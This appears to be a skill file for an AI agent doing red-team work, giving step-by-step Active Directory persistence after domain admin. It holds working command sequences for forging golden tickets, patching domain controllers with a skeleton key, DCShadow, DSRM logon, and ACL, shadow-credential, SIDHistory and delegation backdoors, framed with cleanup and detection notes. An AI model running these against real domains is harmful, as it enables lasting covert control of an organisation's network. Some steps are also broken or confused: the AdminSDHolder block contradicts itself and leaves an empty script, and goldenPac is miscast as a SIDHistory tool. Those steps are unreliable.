---
name: s3x-ad-persistence-tier0
description: Tier-0 persistence — golden/silver/diamond tickets, krbtgt handling, SIDHistory, AdminSDHolder, skeleton key, DSRM, DCShadow, ACL and shadow-credential backdoors, SSP, delegation, GPO and scheduled tasks, each with cleanup and detection cost. Use after domain admin when the objective needs dwell time. Skip one-day jobs where the shell is the deliverable.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [persistence, tier0, golden-ticket, dcsync, krbtgt, admincount, dcshadow, cleanup]
---

# ⚓ Tier-0 Persistence

> Persistence is a debt: every mechanism you add is something the client must
> later find, understand and remove. Charge interest accordingly.

## When to use

- After Domain Admin (or equivalent Tier-0) on an authorized engagement.
- Only when the objective spans more than the current session. Otherwise: none.

## Preconditions

- Domain Admin (or equivalent Tier-0) already achieved and evidenced.
- Objective that spans more than the current session.
- krbtgt hash (or a way to get it) for ticket-based methods.
- Permission to leave artifacts: the RoE may say `destructive: false`.

## Selection matrix — pick the cheapest that survives the client's remediation

| Method | Survives pw reset | Survives reimage | Detection cost | Cleanup cost |
|--------|------------------|------------------|----------------|--------------|
| DA cert (ADCS, long validity) | yes | yes (CA-side) | low-med | low |
| Golden ticket (krbtgt) | yes | yes until 2x reset | med (4769 anomalies) | none |
| SIDHistory injection | yes | yes | med (5136/4765) | low |
| AdminSDHolder ACL | yes | yes | med (SDProp window) | low |
| Skeleton key | yes | no (memory) | low (until reboot) | reboot |
| DSRM admin | yes | no | low | low |
| DCShadow | yes | yes | very low | low |
| ACL backdoor on a DA | yes | yes | high (if they audit ACLs) | low |
| Shadow credentials on a DA | until removed | yes | low-med (5136) | low |
| RBCD backdoor | yes | yes | med | low |
| GPO + scheduled task | yes | yes | low-med | low |
| SSP (`msv1_0`/`kerberos`) | yes | no | low | medium |

Rule of thumb: **one** primary + **one** independent fallback. Three or more is
noise the client cannot maintain.

## Golden ticket

```bash
# krbtgt hash from DCSync, domain SID from any object
impacket-ticketer -nthash <krbtgt_nt> -domain-sid $SID -domain $DOMAIN \
  -spn cifs/dc.$DOMAIN -duration 10 Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass dc.$DOMAIN
```

- Extra sid: `-extra-sid "$SID-512"` makes an arbitrary user a Domain Admin.
- Lifetime: the ticket `endtime` is honoured by services, so a 10-year ticket stays
  valid until krbtgt is rotated twice. Note the exact `endtime` in the report.
- Detection: logon without a preceding 4768, `0x1` PAC anomalies, impossible
  `auth-time` vs `start-time`.

## Diamond / sapphire

Modify the TGT PAC *and* keep it valid by re-signing with the krbtgt key
(`ticketer.py` with `-request` from a real TGT). Used to change group membership
inside a ticket without touching AD. Save for when the client's remediation clears
your golden ticket.

## krbtgt handling

You do not need to reset it (it invalidates everyone). Record:
`nxc smb $DC -u Administrator -H <nt> --ntds` only if needed; capture both
`krbtgt` hashes and the *current* ticket policy. If the client asks for a
"persistence-free" report, the krbtgt hash itself is the artifact.

## SIDHistory

```bash
# add Domain Admin SID history to a low-priv user, on a DC
impacket-goldenPac --target-user "$LOWPRIV" --sid "$SID-512" $DOMAIN/"$U":"$P"@$DC
```
Persists until removed (`5136` on `sIDHistory`), survives resets, but the
injected SID appears in every Kerberos PAC — a good detection target for blue.

## AdminSDHolder

```bash
# grant your principal GenericAll on AdminSDHolder; SDProp applies it in <= 60 min
impacket-dacledit -action write -rights FullControl -principal "$U" -target "CN=AdminSDHolder,CN=System,DC=$D1,DC=$D2" -dc-ip $DC $DOMAIN/"$U":"$P"
# force it now instead of waiting
impacket-secretsdump ... # no -- use the SDProp trigger:
python3 - <<'EOF'
# or: Invoke-ADSDPropagation via a PS session on the PDC
EOF
```
Applied to every `adminCount=1` object. Quiet until SDProp runs, then wide.
Cleanup: remove the ACE *and* wait for the next propagation.

## Skeleton key

```bash
# on a DC, patches the LSASS msv1_0 path so "mimikatz" logs in as any user
mimikatz # privilege::debug
mimikatz # misc::skeleton
```
Low noise, in memory only, dies on DC reboot. Classic and still effective on
single-DC estates. Detection needs LSASS memory inspection.

## DSRM

```bash
# on a DC: set the DSRM password, then allow network logon as that account
ntdsutil "set dsrm password" "reset password on server null" q q
# then registry: DsrmAdminLogonBehavior = 2 on the DC
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DsrmAdminLogonBehavior /t REG_DWORD /d 2 /f
```
Logon as `.\Administrator` with the DSRM password — works even if AD is broken.
Survives reboots, dies on reimage.

## DCShadow

Push changes *from* a rogue DC you control — almost no replication-source events
in the usual places.

```bash
# two shells, one registers the shadow DC, the other pushes
mimikatz # lsadump::dcshadow /object:"CN=$U,CN=Users,DC=$D1,DC=$D2" /attribute:sAMAccountName /value:"backdoor"
mimikatz # lsadump::dcshadow /push
```
Great for adding a group member or a SIDHistory that nobody sees created.

## ACL and shadow-credential backdoors

```bash
# invisible-to-most-audits: grant yourself on a DA *user* object
impacket-dacledit -action write -rights FullControl -principal "$U" -target "$DA_USER" -dc-ip $DC $DOMAIN/"$U":"$P"
# or a key credential on a DA
certipy shadow add -u "$U@$DOMAIN" -p "$P" -account "$DA_USER" -dc-ip $DC
```
ACL backdoors survive password resets and reimages of everything but the object.
Document the exact ACE so the client can `dacledit -action remove`.

## RBCD backdoor

Set `msDS-AllowedToActOnBehalfOfOtherIdentity` on a Tier-0 server to a machine
account you own → S4U2Self/S4U2Proxy to any service on that host.

```bash
impacket-rbcd -delegate-from "$S3XPC$" -delegate-to "$TIER0$" -action write -dc-ip $DC $DOMAIN/"$U":"$P"
```
Keep the machine account alive (password known to you) or the backdoor dies.

## GPO and scheduled tasks

```bash
# find a GPO linked to an OU with Tier-0 members, and write rights on it
# then: computer startup script (runs as SYSTEM on every linked host)
```
Startup scripts are `SYSTEM`, boot-time, and need no user logon. Detection cost is
low because the GPO legitimately changes on many estates. Cleanup = one script
file deletion + `gpupdate`.

## Certificate persistence (preferred where a CA exists)

A forged certificate from a stolen CA key (`certipy forge`) survives every reset,
needs no AD object, and expires only with the cert. See
`s3x-adcs-pki-exploitation`. Always list expiry.

## Telemetry map — detection cost per mechanism

Give the client, per mechanism: the event ID, the object to inspect, the command
to remove it, and the interval at which it re-applies (SDProp 60 min, GPO 90 min,
ticket endtime). Anything re-applying automatically must be listed as *sticky*.

## Failure modes

| Symptom | Cause | Fix |
|---------|-------|-----|
| Golden ticket rejected | wrong domain SID or krbtgt from another domain | re-derive from the target DC |
| SIDHistory ignored | `SID filtering` on the trust, or user not re-logon | test with `whoami /all` as that user |
| AdminSDHolder never applies | SDProp interval not elapsed, PDC not hit | wait 60 min or trigger on the PDC |
| Skeleton key breaks logins | key version mismatch on mixed DCs | test on one DC first |
| DCShadow push fails | shadow DC registration rejected | run from a DC-capable host, check 135/389 reachability |

## Checklist

- [ ] Objective justifies persistence at all
- [ ] One primary + one fallback chosen from the matrix
- [ ] Every artifact has an owner, removal command and expiry
- [ ] Sticky mechanisms (auto re-apply) flagged separately
- [ ] Pre-state of every modified object captured
- [ ] Verified survival of a password reset
- [ ] Full teardown rehearsed and timed

## Handoff

→ `s3x-report-deliverable` (cleanup appendix), `s3x-detection-evasion-validation`
(cost per mechanism), `s3x-windows-stealth-tradecraft` (host-side artifacts).
